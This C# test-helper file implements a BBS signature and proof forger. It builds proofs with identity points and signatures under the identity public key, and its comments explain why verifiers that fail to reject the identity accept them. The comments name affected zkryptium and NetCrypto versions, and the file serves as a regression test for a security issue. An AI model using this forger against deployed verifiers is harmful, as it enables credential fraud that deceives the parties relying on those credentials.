using System.Globalization;
using System.Numerics;
using System.Security.Cryptography;
using Bls = Nethermind.Crypto.Bls;

namespace NetCrypto.Tests.Crypto;

/// <summary>
/// Test-only BBS (BLS12-381-SHA-256, draft-irtf-cfrg-bbs-signatures-10) forger for issue #51:
/// builds proofs with <c>Abar = Bbar = Identity_G1</c>, and signatures under the identity public
/// key, from public data alone — no secret key, no signature from the issuer.
/// </summary>
/// <remarks>
/// <para>
/// Why the proof forgery works against a verifier that does not reject the identity (zkryptium up
/// to 0.8.2, which NetCrypto shipped as 0.6.1 through 1.7.1). With <c>Abar = Bbar = 0</c> the
/// pairing check <c>e(Abar, W)·e(Bbar, −BP2) = 1</c> holds for every key, and ProofVerifyInit
/// computes <c>T1 = Bbar·c + Abar·e^ + D·r1^ = D·r1^</c> and
/// <c>T2 = Bv·c + D·r3^ + Σ H_j·m^_j</c>, where <c>Bv = P1 + Q_1·domain + Σ H_i·msg_i</c> is
/// public. Choose <c>D = k·Bv</c>, <c>T1 = r1^·D</c>, <c>T2 = s·Bv + Σ m^_j·H_j</c>; hash for
/// <c>c</c>; then <c>r3^ = (s − c)/k</c> makes the verifier's <c>T2</c> equal the chosen one, so
/// its challenge equals <c>c</c>.
/// </para>
/// <para>
/// Every primitive here is pinned to draft-10 published bytes by
/// <see cref="BbsForgerDraft10PinTests"/>, and <see cref="SatisfiesVerificationEquations"/> checks
/// a forged proof against the draft's verification equations with the identity check left out —
/// so a forgery that the provider rejects is rejected because of that check, not because the
/// forger is wrong.
/// </para>
/// <para>
/// Points are carried as 48-byte compressed encodings: Nethermind's <c>P1</c> is a ref struct
/// that blst mutates in place.
/// </para>
/// </remarks>
internal static class BbsProofForger
{
    /// <summary>api_id for BLS12-381-SHA-256 (draft-10 §3.5, §7.2.2).</summary>
    public static readonly byte[] ApiId = "BBS_BLS12381G1_XMD:SHA-256_SSWU_RO_H2G_HM2S_"u8.ToArray();

    /// <summary>The BLS12-381 scalar field order r.</summary>
    public static readonly BigInteger R = BigInteger.Parse(
        "073eda753299d7d483339d80809a1d80553bda402fffe5bfeffffffff00000001", NumberStyles.HexNumber);

    /// <summary>draft-10 §7.2.2: P1 for BLS12-381-SHA-256.</summary>
    public static readonly byte[] P1 = Convert.FromHexString(
        "a8ce256102840821a3e94ea9025e4662b205762f9776b3a766c872b948f1fd225e7c59698588e70d11406d161b4e28c9");

    /// <summary>Compressed Identity_G1: the compression and infinity flags, then zeros.</summary>
    public static byte[] IdentityG1()
    {
        var b = new byte[48];
        b[0] = 0xC0;
        return b;
    }

    /// <summary>Compressed Identity_G2: the public key of the zero secret key.</summary>
    public static byte[] IdentityG2()
    {
        var b = new byte[96];
        b[0] = 0xC0;
        return b;
    }

    public static byte[] Concat(params byte[][] parts)
    {
        var result = new byte[parts.Sum(p => p.Length)];
        var offset = 0;
        foreach (var part in parts)
        {
            part.CopyTo(result, offset);
            offset += part.Length;
        }

        return result;
    }

    public static byte[] I2Osp(ulong value, int length)
    {
        var result = new byte[length];
        for (var i = length - 1; i >= 0; i--)
        {
            result[i] = (byte)(value & 0xFF);
            value >>= 8;
        }

        return result;
    }

    /// <summary>RFC 9380 §5.3.1 expand_message_xmd with SHA-256.</summary>
    public static byte[] ExpandMessageXmd(byte[] message, byte[] dst, int length)
    {
        var ell = (length + 31) / 32;
        if (ell > 255 || length > 65535 || dst.Length > 255)
            throw new ArgumentException("expand_message_xmd bounds exceeded.");

        var dstPrime = Concat(dst, I2Osp((ulong)dst.Length, 1));
        var b0 = SHA256.HashData(Concat(new byte[64], message, I2Osp((ulong)length, 2), [0], dstPrime));
        var bi = SHA256.HashData(Concat(b0, [1], dstPrime));
        var uniform = new List<byte>(bi);
        for (var i = 2; i <= ell; i++)
        {
            var mixed = new byte[32];
            for (var k = 0; k < 32; k++)
                mixed[k] = (byte)(b0[k] ^ bi[k]);
            bi = SHA256.HashData(Concat(mixed, [(byte)i], dstPrime));
            uniform.AddRange(bi);
        }

        return uniform.Take(length).ToArray();
    }

    /// <summary>draft-10 §4.2.2 hash_to_scalar: OS2IP(expand_message(msg, dst, 48)) mod r.</summary>
    public static BigInteger HashToScalar(byte[] message, byte[] dst) =>
        new BigInteger(ExpandMessageXmd(message, dst, 48), isUnsigned: true, isBigEndian: true) % R;

    /// <summary>A scalar as 32 big-endian bytes (I2OSP), reduced mod r.</summary>
    public static byte[] Scalar(BigInteger value)
    {
        value = ((value % R) + R) % R;
        var bytes = value.ToByteArray(isUnsigned: true, isBigEndian: true);
        var result = new byte[32];
        bytes.CopyTo(result, 32 - bytes.Length);
        return result;
    }

    public static BigInteger ScalarFrom(ReadOnlySpan<byte> bigEndian) => new(bigEndian, isUnsigned: true, isBigEndian: true);

    public static byte[] Mul(byte[] point, BigInteger k)
    {
        var p = new Bls.P1(point);
        var littleEndian = Scalar(k);
        Array.Reverse(littleEndian); // blst takes the scalar little-endian
        return p.Mult(littleEndian).Compress();
    }

    public static byte[] Add(byte[] a, byte[] b)
    {
        var x = new Bls.P1(a);
        var y = new Bls.P1(b);
        return x.Add(y).Compress();
    }

    public static BigInteger RandomScalar()
    {
        while (true)
        {
            var s = ScalarFrom(RandomNumberGenerator.GetBytes(48)) % R;
            if (!s.IsZero)
                return s;
        }
    }

    /// <summary>draft-10 §4.1.1 create_generators: <c>(Q_1, H_1, …, H_{count−1})</c>.</summary>
    public static List<byte[]> CreateGenerators(int count)
    {
        var seedDst = Concat(ApiId, "SIG_GENERATOR_SEED_"u8.ToArray());
        var generatorDst = Concat(ApiId, "SIG_GENERATOR_DST_"u8.ToArray());
        var v = ExpandMessageXmd(Concat(ApiId, "MESSAGE_GENERATOR_SEED"u8.ToArray()), seedDst, 48);
        var generators = new List<byte[]>(count);
        for (var i = 1; i <= count; i++)
        {
            v = ExpandMessageXmd(Concat(v, I2Osp((ulong)i, 8)), seedDst, 48);
            var g = new Bls.P1();
            generators.Add(g.HashTo(v, generatorDst, ReadOnlySpan<byte>.Empty).Compress());
        }

        return generators;
    }

    /// <summary>draft-10 §4.1.2 map_to_scalar (hash variant).</summary>
    public static BigInteger MapToScalar(byte[] message) =>
        HashToScalar(message, Concat(ApiId, "MAP_MSG_TO_SCALAR_AS_HASH_"u8.ToArray()));

    /// <summary>draft-10 §4.2.3 calculate_domain.</summary>
    public static BigInteger Domain(byte[] publicKey, byte[] q1, IReadOnlyList<byte[]> h, byte[] header)
    {
        var parts = new List<byte[]> { publicKey, I2Osp((ulong)h.Count, 8), q1 };
        parts.AddRange(h);
        parts.Add(ApiId);
        parts.Add(I2Osp((ulong)header.Length, 8));
        parts.Add(header);
        return HashToScalar(Concat(parts.ToArray()), Concat(ApiId, "H2S_"u8.ToArray()));
    }

    /// <summary>draft-10 §3.7.4 ProofChallengeCalculate.</summary>
    public static BigInteger Challenge(
        IReadOnlyList<(int Index, BigInteger Message)> disclosed,
        byte[] abar, byte[] bbar, byte[] d, byte[] t1, byte[] t2, BigInteger domain, byte[] presentationHeader)
    {
        var parts = new List<byte[]> { I2Osp((ulong)disclosed.Count, 8) };
        foreach (var (index, message) in disclosed)
        {
            parts.Add(I2Osp((ulong)index, 8));
            parts.Add(Scalar(message));
        }

        parts.AddRange([abar, bbar, d, t1, t2, Scalar(domain), I2Osp((ulong)presentationHeader.Length, 8), presentationHeader]);
        return HashToScalar(Concat(parts.ToArray()), Concat(ApiId, "H2S_"u8.ToArray()));
    }

    /// <summary><c>Bv = P1 + Q_1·domain + Σ H_i·msg_i</c> over the disclosed messages.</summary>
    private static byte[] DisclosedCommitment(
        byte[] q1, IReadOnlyList<byte[]> h, BigInteger domain, IEnumerable<(int Index, BigInteger Message)> disclosed)
    {
        var bv = Add(P1, Mul(q1, domain));
        foreach (var (index, message) in disclosed)
            bv = Add(bv, Mul(h[index], message));
        return bv;
    }

    /// <summary>
    /// A proof over <paramref name="messageCount"/> signed messages that discloses
    /// <paramref name="disclosed"/> — any content at all — made from <paramref name="publicKey"/>
    /// alone. Its <c>Abar</c> and <c>Bbar</c> are the identity.
    /// </summary>
    public static byte[] ForgeProof(
        byte[] publicKey, int messageCount, IReadOnlyDictionary<int, byte[]> disclosed, byte[] header, byte[] presentationHeader)
    {
        var generators = CreateGenerators(messageCount + 1);
        var q1 = generators[0];
        var h = generators.Skip(1).ToList();
        var domain = Domain(publicKey, q1, h, header);

        var disclosedScalars = disclosed.OrderBy(kv => kv.Key).Select(kv => (kv.Key, MapToScalar(kv.Value))).ToList();
        var bv = DisclosedCommitment(q1, h, domain, disclosedScalars);

        var undisclosed = Enumerable.Range(0, messageCount).Where(j => !disclosed.ContainsKey(j)).ToList();
        var mHat = undisclosed.Select(_ => RandomScalar()).ToList();
        var k = RandomScalar();
        var r1Hat = RandomScalar();
        var eHat = RandomScalar();
        var s = RandomScalar();

        var d = Mul(bv, k);
        var t1 = Mul(d, r1Hat);
        var t2 = Mul(bv, s);
        for (var j = 0; j < undisclosed.Count; j++)
            t2 = Add(t2, Mul(h[undisclosed[j]], mHat[j]));

        var abar = IdentityG1();
        var bbar = IdentityG1();
        var c = Challenge(disclosedScalars, abar, bbar, d, t1, t2, domain, presentationHeader);
        var r3Hat = ((s - c) % R + R) % R * BigInteger.ModPow(k, R - 2, R) % R;

        var parts = new List<byte[]> { abar, bbar, d, Scalar(eHat), Scalar(r1Hat), Scalar(r3Hat) };
        parts.AddRange(mHat.Select(Scalar));
        parts.Add(Scalar(c));
        return Concat(parts.ToArray());
    }

    /// <summary>
    /// draft-10 CoreProofVerify (§3.6.4, with ProofVerifyInit §3.7.3 and the octets_to_proof
    /// layout of §4.2.4.5) <b>without</b> step 7 of octets_to_proof, the identity check — what a
    /// verifier that accepts the identity computes. The pairing check is not evaluated: it holds
    /// trivially when <c>Abar</c> and <c>Bbar</c> are both the identity, and the method returns
    /// false for any other proof, so <c>true</c> means "a forgery such a verifier accepts".
    /// </summary>
    public static bool SatisfiesVerificationEquations(
        byte[] publicKey, byte[] proof, IReadOnlyDictionary<int, byte[]> disclosed, byte[] header, byte[] presentationHeader)
    {
        if (proof.Length < 272 || (proof.Length - 144) % 32 != 0)
            return false;
        var abar = proof[..48];
        var bbar = proof[48..96];
        var d = proof[96..144];
        if (!abar.AsSpan().SequenceEqual(IdentityG1()) || !bbar.AsSpan().SequenceEqual(IdentityG1()))
            return false;

        var eHat = ScalarFrom(proof.AsSpan(144, 32));
        var r1Hat = ScalarFrom(proof.AsSpan(176, 32));
        var r3Hat = ScalarFrom(proof.AsSpan(208, 32));
        var u = (proof.Length - 240) / 32 - 1;
        var mHat = Enumerable.Range(0, u).Select(j => ScalarFrom(proof.AsSpan(240 + 32 * j, 32))).ToList();
        var c = ScalarFrom(proof.AsSpan(proof.Length - 32, 32));

        var messageCount = u + disclosed.Count;
        var generators = CreateGenerators(messageCount + 1);
        var q1 = generators[0];
        var h = generators.Skip(1).ToList();
        var domain = Domain(publicKey, q1, h, header);
        var disclosedScalars = disclosed.OrderBy(kv => kv.Key).Select(kv => (kv.Key, MapToScalar(kv.Value))).ToList();
        if (disclosedScalars.Any(x => x.Key < 0 || x.Key >= messageCount))
            return false;

        var t1 = Add(Add(Mul(bbar, c), Mul(abar, eHat)), Mul(d, r1Hat));
        var t2 = Add(Mul(DisclosedCommitment(q1, h, domain, disclosedScalars), c), Mul(d, r3Hat));
        var undisclosed = Enumerable.Range(0, messageCount).Where(j => !disclosed.ContainsKey(j)).ToList();
        for (var j = 0; j < u; j++)
            t2 = Add(t2, Mul(h[undisclosed[j]], mHat[j]));

        return Challenge(disclosedScalars, abar, bbar, d, t1, t2, domain, presentationHeader) == c;
    }

    /// <summary>
    /// A signature over <paramref name="messages"/> under the identity public key, made without
    /// any secret: with <c>W = Identity_G2</c> the verification equation
    /// <c>e(A, W + BP2·e)·e(B, −BP2) = 1</c> reduces to <c>A·e = B</c>, so
    /// <c>A = B·e⁻¹</c> for any <c>e</c>. Returns the 80-byte signature and <c>B</c>.
    /// </summary>
    public static (byte[] Signature, byte[] B) ForgeIdentityKeySignature(IReadOnlyList<byte[]> messages, byte[] header)
    {
        var generators = CreateGenerators(messages.Count + 1);
        var q1 = generators[0];
        var h = generators.Skip(1).ToList();
        var domain = Domain(IdentityG2(), q1, h, header);
        var b = DisclosedCommitment(q1, h, domain, messages.Select((m, i) => (i, MapToScalar(m))));
        var e = RandomScalar();
        var a = Mul(b, BigInteger.ModPow(e, R - 2, R));
        return (Concat(a, Scalar(e)), b);
    }
}
